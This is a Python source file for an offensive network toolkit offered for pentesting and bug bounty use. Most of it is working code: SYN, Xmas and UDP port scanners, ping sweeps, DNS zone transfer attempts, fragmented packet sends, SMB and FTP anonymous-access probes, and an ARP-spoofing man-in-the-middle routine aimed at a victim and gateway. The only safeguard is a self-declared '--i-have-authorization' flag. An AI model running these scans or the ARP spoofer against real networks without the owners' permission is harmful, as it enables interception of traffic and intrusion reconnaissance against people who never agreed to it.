#!/usr/bin/env python3
"""
nettoolkit.py

A small offensive-recon toolkit I put together while studying TCP/IP for
pentesting / bug bounty work. It wraps a bunch of the classic techniques
(SYN/Xmas/UDP scanning, ICMP sweeps, ARP spoofing, DNS zone transfer,
fragmentation, basic SMB/FTP checks) into one CLI instead of juggling ten
different one-liners.

Defensive/blue-team side (ARP spoof detection, basic scan detection) is
planned for v2 - not in here yet.

READ THIS BEFORE YOU RUN ANYTHING
----------------------------------
Almost every command here talks to a target without its owner's software
asking it to - that's the definition of scanning/intrusion, no matter how
"light" it feels. Only point this at:
  - hosts/networks you own, or
  - a scope you have WRITTEN permission to test (bug bounty program, CTF
    box, client engagement with signed authorization, etc.)

You are the one responsible for how you use this, not the tool.

Setup:
    pip install scapy dnspython --break-system-packages
    # SYN/Xmas/UDP/ping/frag/arpspoof all need raw sockets -> run as root.

Changelog:
    v1.0 - first working version: subnet calc, syn/xmas/udp scan, ping
           sweep, banner grab, route table, AXFR attempt, frag test,
           arp spoof
    v1.1 - added: report export (json/csv/html), simple OS fingerprint
           guess on synscan, smb/ftp anonymous-access checks, multi-target
           input via file, authorization flag on every intrusive command
"""

import argparse
import csv
import ipaddress
import json
import os
import socket
import subprocess
import sys
import time

# scapy is heavy and not needed for every command, so it's only pulled in
# when something actually needs raw packets (keeps --help etc. snappy even
# if scapy isn't installed yet)
def _require_scapy():
    try:
        from scapy.all import IP, TCP, UDP, ICMP, send, sr1, fragment, ARP, Ether, srp
        return dict(IP=IP, TCP=TCP, UDP=UDP, ICMP=ICMP, send=send, sr1=sr1,
                     fragment=fragment, ARP=ARP, Ether=Ether, srp=srp)
    except ImportError:
        sys.exit("[!] Need scapy for this one. Install with:\n"
                  "    pip install scapy --break-system-packages")


def _require_root():
    try:
        if os.geteuid() != 0:
            sys.exit("[!] Needs root to build raw packets. Run it with sudo.")
    except AttributeError:
        pass  # no geteuid on Windows, just skip the check there


def _require_auth(args):
    """Every command that actually touches a target gates on this flag.
    It's not real protection, it's a speed bump + a reminder - but a
    reminder is better than nothing."""
    if not getattr(args, "i_have_authorization", False):
        sys.exit(
            "[!] This talks to a real target (scan / probe / spoof).\n"
            "    Only run it against something you own or have WRITTEN\n"
            "    permission to test. Re-run with --i-have-authorization\n"
            "    once that's actually true."
        )


def _parse_ports(ports_str):
    """'22,80,443' / '1-1024' / a mix of both -> sorted list of ints."""
    ports = set()
    for part in ports_str.split(","):
        part = part.strip()
        if "-" in part:
            start, end = part.split("-")
            ports.update(range(int(start), int(end) + 1))
        else:
            ports.add(int(part))
    return sorted(ports)


def _load_targets(target_arg, targets_file_arg):
    """Lets commands take either a single target or a text file (one
    host/ip per line, '#' comments allowed)."""
    if targets_file_arg:
        targets = []
        with open(targets_file_arg) as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#"):
                    targets.append(line)
        if not targets:
            sys.exit(f"[!] {targets_file_arg} has no usable targets in it.")
        return targets
    if target_arg:
        return [target_arg]
    sys.exit("[!] Give me a target, or --targets-file with a list of them.")


def _save_report(rows, path):
    """rows = list of dicts, all with the same keys. Figures out json/csv/
    html from the file extension. Not fancy, just needs to produce
    something I can paste into a report or screenshot for a write-up."""
    if not rows:
        print("[*] Nothing to save - results list was empty.")
        return
    ext = path.rsplit(".", 1)[-1].lower() if "." in path else ""
    if ext == "json":
        with open(path, "w") as f:
            json.dump(rows, f, indent=2)
    elif ext == "csv":
        with open(path, "w", newline="") as f:
            w = csv.DictWriter(f, fieldnames=list(rows[0].keys()))
            w.writeheader()
            w.writerows(rows)
    elif ext in ("html", "htm"):
        cols = list(rows[0].keys())
        html = ["<html><head><meta charset='utf-8'>",
                "<style>table{border-collapse:collapse;font-family:monospace}"
                "td,th{border:1px solid #999;padding:4px 10px}"
                "th{background:#222;color:#fff}</style></head><body>",
                "<table><tr>" + "".join(f"<th>{c}</th>" for c in cols) + "</tr>"]
        for row in rows:
            html.append("<tr>" + "".join(f"<td>{row[c]}</td>" for c in cols) + "</tr>")
        html.append("</table></body></html>")
        with open(path, "w") as f:
            f.write("\n".join(html))
    else:
        # don't silently lose results just because the extension was wrong
        fallback = path + ".json"
        with open(fallback, "w") as f:
            json.dump(rows, f, indent=2)
        print(f"[!] Didn't recognize '.{ext}', saved as json instead: {fallback}")
        return
    print(f"[*] Report saved -> {path}")


def _guess_os(ttl, window):
    """Quick and dirty OS guess from TTL + TCP window size. This is NOT
    reliable (middleboxes, custom kernels, VPNs all mess with it) - it's a
    hint, same as nmap's -O is a hint, not a fact."""
    if ttl is None:
        return "unknown (no TCP response captured)"
    if ttl <= 64:
        base, name = 64, "Linux / Unix / macOS"
    elif ttl <= 128:
        base, name = 128, "Windows"
    else:
        base, name = 255, "network gear / older Unix (e.g. Cisco, Solaris)"
    hops = base - ttl
    return f"probably {name}  (TTL={ttl}, ~{hops} hop(s) away, window={window})"


# ---------------------------------------------------------------------
# subnetting
# ---------------------------------------------------------------------
def cmd_subnet(args):
    net = ipaddress.ip_network(args.cidr, strict=False)
    host_bits = net.max_prefixlen - net.prefixlen
    total = 2 ** host_bits
    usable = max(total - 2, 0) if net.version == 4 and net.prefixlen < 31 else total

    print(f"Network:            {net}")
    print(f"Network address:    {net.network_address}")
    if net.version == 4:
        print(f"Netmask:            {net.netmask}")
        print(f"Broadcast address:  {net.broadcast_address}")
    print(f"Host bits:          {host_bits}")
    print(f"Total addresses:    {total:,}")
    print(f"Usable addresses:   {usable:,}")
    print(f"First host:         {list(net.hosts())[0] if usable else '-'}")
    print(f"Last host:          {list(net.hosts())[-1] if usable else '-'}")


# ---------------------------------------------------------------------
# SYN scan (+ OS guess, report export, multi-target)
# ---------------------------------------------------------------------
def cmd_synscan(args):
    _require_auth(args)
    _require_root()
    s = _require_scapy()
    ports = _parse_ports(args.ports)
    targets = _load_targets(args.target, args.targets_file)

    all_rows = []
    for target in targets:
        print(f"[*] SYN scan on {target} ({len(ports)} ports)...")
        open_ports = []
        fingerprint_pkt = None  # first SYN-ACK we get back, used for the OS guess

        for port in ports:
            pkt = s["IP"](dst=target) / s["TCP"](dport=port, flags="S")
            resp = s["sr1"](pkt, timeout=args.timeout, verbose=0)

            if resp is None:
                status = "filtered/no response"
            elif resp.haslayer(s["TCP"]) and resp[s["TCP"]].flags == 0x12:  # SYN-ACK
                status = "open"
                open_ports.append(port)
                if fingerprint_pkt is None:
                    fingerprint_pkt = resp
                # close the half-open connection cleanly, no reason to leave
                # junk sitting in the target's SYN queue
                rst = s["IP"](dst=target) / s["TCP"](dport=port, flags="R",
                                                       seq=resp[s["TCP"]].ack)
                s["send"](rst, verbose=0)
            elif resp.haslayer(s["TCP"]) and resp[s["TCP"]].flags == 0x14:  # RST-ACK
                status = "closed"
            else:
                status = f"unexpected ({resp.summary()})"

            print(f"  {target}:{port:<5} {status}")
            all_rows.append({"target": target, "port": port, "status": status})

        print(f"[*] {target}: open ports = {open_ports if open_ports else 'none'}")
        if fingerprint_pkt is not None:
            ttl = fingerprint_pkt[s["IP"]].ttl
            window = fingerprint_pkt[s["TCP"]].window
            print(f"[*] {target}: OS guess -> {_guess_os(ttl, window)}")
        print()

    if args.output:
        _save_report(all_rows, args.output)


# ---------------------------------------------------------------------
# Xmas scan
# ---------------------------------------------------------------------
def cmd_xmasscan(args):
    _require_auth(args)
    _require_root()
    s = _require_scapy()
    ports = _parse_ports(args.ports)
    print(f"[*] Xmas scan on {args.target} ({len(ports)} ports)...")
    rows = []
    for port in ports:
        pkt = s["IP"](dst=args.target) / s["TCP"](dport=port, flags="FPU")
        resp = s["sr1"](pkt, timeout=args.timeout, verbose=0)
        if resp is None:
            status = "open or filtered (no response, per RFC 793)"
        elif resp.haslayer(s["TCP"]) and resp[s["TCP"]].flags == 0x14:
            status = "closed (got RST)"
        else:
            status = f"unexpected ({resp.summary()})"
        print(f"  port {port:>5}: {status}")
        rows.append({"target": args.target, "port": port, "status": status})
    if args.output:
        _save_report(rows, args.output)


# ---------------------------------------------------------------------
# UDP scan
# ---------------------------------------------------------------------
def cmd_udpscan(args):
    _require_auth(args)
    s = _require_scapy()
    ports = _parse_ports(args.ports)
    targets = _load_targets(args.target, args.targets_file)

    all_rows = []
    for target in targets:
        print(f"[*] UDP scan on {target} ({len(ports)} ports)...")
        for port in ports:
            pkt = s["IP"](dst=target) / s["UDP"](dport=port)
            resp = s["sr1"](pkt, timeout=args.timeout, verbose=0)
            if resp is None:
                status = "open or filtered (no response)"
            elif resp.haslayer(s["ICMP"]):
                t, c = resp.getlayer(s["ICMP"]).type, resp.getlayer(s["ICMP"]).code
                status = "closed (port-unreachable)" if (t, c) == (3, 3) else f"filtered (ICMP {t}/{c})"
            else:
                status = "open (got a direct reply)"
            print(f"  {target}:{port:<5} {status}")
            all_rows.append({"target": target, "port": port, "status": status})

    if args.output:
        _save_report(all_rows, args.output)


# ---------------------------------------------------------------------
# ping sweep
# ---------------------------------------------------------------------
def cmd_pingsweep(args):
    _require_auth(args)
    _require_root()
    s = _require_scapy()
    net = ipaddress.ip_network(args.cidr, strict=False)
    print(f"[*] Sweeping {net} - might take a bit on a big range...")
    rows = []
    for ip in net.hosts():
        resp = s["sr1"](s["IP"](dst=str(ip)) / s["ICMP"](), timeout=args.timeout, verbose=0)
        if resp is not None:
            print(f"  {ip}  alive")
            rows.append({"ip": str(ip), "status": "alive"})
    print(f"[*] Live hosts: {len(rows)}")
    if args.output:
        _save_report(rows, args.output)


# ---------------------------------------------------------------------
# banner grab (plain socket, no raw packets needed)
# ---------------------------------------------------------------------
def cmd_banner(args):
    print(f"[*] Grabbing banner from {args.target}:{args.port} ...")
    try:
        with socket.create_connection((args.target, args.port), timeout=args.timeout) as sock:
            try:
                sock.sendall(b"HEAD / HTTP/1.0\r\n\r\n")  # harmless if the service ignores it
            except OSError:
                pass
            sock.settimeout(args.timeout)
            data = sock.recv(1024)
            print(data.decode(errors="replace").strip() or "(empty response)")
    except Exception as exc:
        print(f"[!] couldn't connect: {exc}")


# ---------------------------------------------------------------------
# routing table
# ---------------------------------------------------------------------
def cmd_route(_args):
    print("[*] current routing table:\n")
    try:
        out = subprocess.run(["ip", "route"], capture_output=True, text=True, check=True)
        print(out.stdout)
    except Exception:
        try:
            out = subprocess.run(["route", "-n"], capture_output=True, text=True, check=True)
            print(out.stdout)
        except Exception as exc:
            print(f"[!] couldn't read routing table: {exc}")


# ---------------------------------------------------------------------
# DNS zone transfer attempt
# ---------------------------------------------------------------------
def cmd_axfr(args):
    _require_auth(args)
    try:
        import dns.query
        import dns.zone
    except ImportError:
        sys.exit("[!] Need dnspython for this. pip install dnspython --break-system-packages")
    print(f"[*] trying AXFR for {args.domain} via {args.nameserver} ...")
    try:
        z = dns.zone.from_xfr(dns.query.xfr(args.nameserver, args.domain, timeout=args.timeout))
        names = sorted(z.nodes.keys(), key=str)
        print(f"[+] zone transfer worked! {len(names)} records:")
        for n in names:
            print(f"  {n}")
    except Exception as exc:
        print(f"[-] failed (expected on pretty much any modern server): {exc}")


# ---------------------------------------------------------------------
# fragmentation test
# ---------------------------------------------------------------------
def cmd_fragtest(args):
    _require_auth(args)
    _require_root()
    s = _require_scapy()
    payload = s["IP"](dst=args.target) / s["UDP"](dport=args.port) / (b"A" * 1200)
    frags = list(s["fragment"](payload, fragsize=args.fragsize))
    print(f"[*] splitting into {len(frags)} fragment(s) (fragsize={args.fragsize}B) -> "
          f"{args.target}:{args.port}")
    for i, frag in enumerate(frags, 1):
        s["send"](frag, verbose=0)
        print(f"  sent {i}/{len(frags)} (offset={frag.frag * 8})")
    print("[*] done - check the target in Wireshark to see how it reassembles these.")


# ---------------------------------------------------------------------
# SMB null-session check
# ---------------------------------------------------------------------
def cmd_smbcheck(args):
    _require_auth(args)
    print(f"[*] checking SMB null session on {args.target} ...")
    try:
        out = subprocess.run(
            ["smbclient", "-L", f"//{args.target}", "-N"],
            capture_output=True, text=True, timeout=args.timeout,
        )
    except FileNotFoundError:
        print("[!] smbclient isn't installed. On Kali: sudo apt install smbclient")
        print(f"    (or run manually: smbclient -L //{args.target} -N)")
        return
    except subprocess.TimeoutExpired:
        print("[!] timed out - port 445 might be filtered.")
        return

    combined = (out.stdout or "") + (out.stderr or "")
    if "NT_STATUS_ACCESS_DENIED" in combined or "NT_STATUS_LOGON_FAILURE" in combined:
        print("[-] null session rejected (good - anonymous access is disabled)")
    elif out.returncode == 0 and "Sharename" in combined:
        print("[+] null session ALLOWED - anonymous user can list shares:")
        print(combined)
    else:
        print("[?] inconclusive, raw output below:")
        print(combined or "(nothing came back)")


# ---------------------------------------------------------------------
# FTP anonymous login check
# ---------------------------------------------------------------------
def cmd_ftpcheck(args):
    _require_auth(args)
    import ftplib
    print(f"[*] checking anonymous FTP login on {args.target}:{args.port} ...")
    try:
        ftp = ftplib.FTP()
        ftp.connect(args.target, args.port, timeout=args.timeout)
        welcome = ftp.getwelcome()
        ftp.login()  # no args = anonymous/anonymous
        print("[+] anonymous login ALLOWED")
        print(f"    banner: {welcome}")
        try:
            listing = ftp.nlst()
            print(f"    can list root dir ({len(listing)} entries): {listing[:10]}")
        except Exception:
            print("    logged in, but couldn't list the root directory")
        ftp.quit()
    except ftplib.error_perm as exc:
        print(f"[-] anonymous login rejected: {exc}")
    except Exception as exc:
        print(f"[!] couldn't connect: {exc}")


# ---------------------------------------------------------------------
# ARP spoofing
# ---------------------------------------------------------------------
def cmd_arpspoof(args):
    _require_auth(args)
    _require_root()
    s = _require_scapy()

    def get_mac(ip):
        ans, _ = s["srp"](s["Ether"](dst="ff:ff:ff:ff:ff:ff") / s["ARP"](pdst=ip),
                           timeout=2, verbose=0)
        for _, rcv in ans:
            return rcv.hwsrc
        return None

    victim_mac = get_mac(args.victim)
    gateway_mac = get_mac(args.gateway)
    if not victim_mac or not gateway_mac:
        sys.exit("[!] couldn't resolve a MAC for one of these - are they both on this LAN?")

    print(f"[*] victim {args.victim} ({victim_mac})  |  gateway {args.gateway} ({gateway_mac})")
    print("[*] spoofing started, Ctrl+C to stop and put the ARP tables back.")
    try:
        while True:
            s["send"](s["ARP"](op=2, pdst=args.victim, hwdst=victim_mac, psrc=args.gateway), verbose=0)
            s["send"](s["ARP"](op=2, pdst=args.gateway, hwdst=gateway_mac, psrc=args.victim), verbose=0)
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("\n[*] restoring real ARP entries...")
        for _ in range(5):
            s["send"](s["ARP"](op=2, pdst=args.victim, hwdst=victim_mac,
                                psrc=args.gateway, hwsrc=gateway_mac), verbose=0)
            s["send"](s["ARP"](op=2, pdst=args.gateway, hwdst=gateway_mac,
                                psrc=args.victim, hwsrc=victim_mac), verbose=0)
        print("[*] done.")


# ---------------------------------------------------------------------
# CLI wiring
# ---------------------------------------------------------------------
def _add_auth_flag(sp):
    sp.add_argument("--i-have-authorization", action="store_true",
                     help="you actually have permission to test this target")


def build_parser():
    p = argparse.ArgumentParser(
        prog="nettoolkit.py",
        description="Offensive TCP/IP toolkit for authorized pentesting/bug bounty work.")
    sub = p.add_subparsers(dest="command", required=True)

    sp = sub.add_parser("subnet", help="subnet math (CIDR breakdown)")
    sp.add_argument("cidr", help="e.g. 10.10.50.17/24")
    sp.set_defaults(func=cmd_subnet)

    sp = sub.add_parser("synscan", help="half-open SYN scan + OS guess")
    sp.add_argument("target", nargs="?", help="single target (omit if using --targets-file)")
    sp.add_argument("--targets-file", help="text file, one host per line")
    sp.add_argument("-p", "--ports", default="1-1024")
    sp.add_argument("-t", "--timeout", type=float, default=1.0)
    sp.add_argument("-o", "--output", help="save results: .json / .csv / .html")
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_synscan)

    sp = sub.add_parser("xmasscan", help="Xmas scan (FIN+PSH+URG)")
    sp.add_argument("target")
    sp.add_argument("-p", "--ports", default="1-1024")
    sp.add_argument("-t", "--timeout", type=float, default=1.0)
    sp.add_argument("-o", "--output", help="save results: .json / .csv / .html")
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_xmasscan)

    sp = sub.add_parser("udpscan", help="UDP port scan")
    sp.add_argument("target", nargs="?")
    sp.add_argument("--targets-file")
    sp.add_argument("-p", "--ports", default="53,67,69,123,161")
    sp.add_argument("-t", "--timeout", type=float, default=2.0)
    sp.add_argument("-o", "--output", help="save results: .json / .csv / .html")
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_udpscan)

    sp = sub.add_parser("pingsweep", help="find live hosts via ICMP")
    sp.add_argument("cidr", help="e.g. 192.168.1.0/24")
    sp.add_argument("-t", "--timeout", type=float, default=1.0)
    sp.add_argument("-o", "--output", help="save results: .json / .csv / .html")
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_pingsweep)

    sp = sub.add_parser("banner", help="grab a service banner")
    sp.add_argument("target")
    sp.add_argument("port", type=int)
    sp.add_argument("-t", "--timeout", type=float, default=3.0)
    sp.set_defaults(func=cmd_banner)

    sp = sub.add_parser("route", help="show the routing table")
    sp.set_defaults(func=cmd_route)

    sp = sub.add_parser("axfr", help="try a DNS zone transfer")
    sp.add_argument("domain")
    sp.add_argument("nameserver")
    sp.add_argument("-t", "--timeout", type=float, default=5.0)
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_axfr)

    sp = sub.add_parser("fragtest", help="send a fragmented UDP payload")
    sp.add_argument("target")
    sp.add_argument("port", type=int)
    sp.add_argument("--fragsize", type=int, default=8)
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_fragtest)

    sp = sub.add_parser("smbcheck", help="check for SMB null-session access")
    sp.add_argument("target")
    sp.add_argument("-t", "--timeout", type=float, default=10.0)
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_smbcheck)

    sp = sub.add_parser("ftpcheck", help="check for anonymous FTP login")
    sp.add_argument("target")
    sp.add_argument("port", type=int, nargs="?", default=21)
    sp.add_argument("-t", "--timeout", type=float, default=5.0)
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_ftpcheck)

    sp = sub.add_parser("arpspoof", help="ARP spoof between two hosts (local MITM)")
    sp.add_argument("--victim", required=True)
    sp.add_argument("--gateway", required=True)
    sp.add_argument("--iface", required=True)
    sp.add_argument("--interval", type=float, default=2.0)
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_arpspoof)

    return p


def main():
    args = build_parser().parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
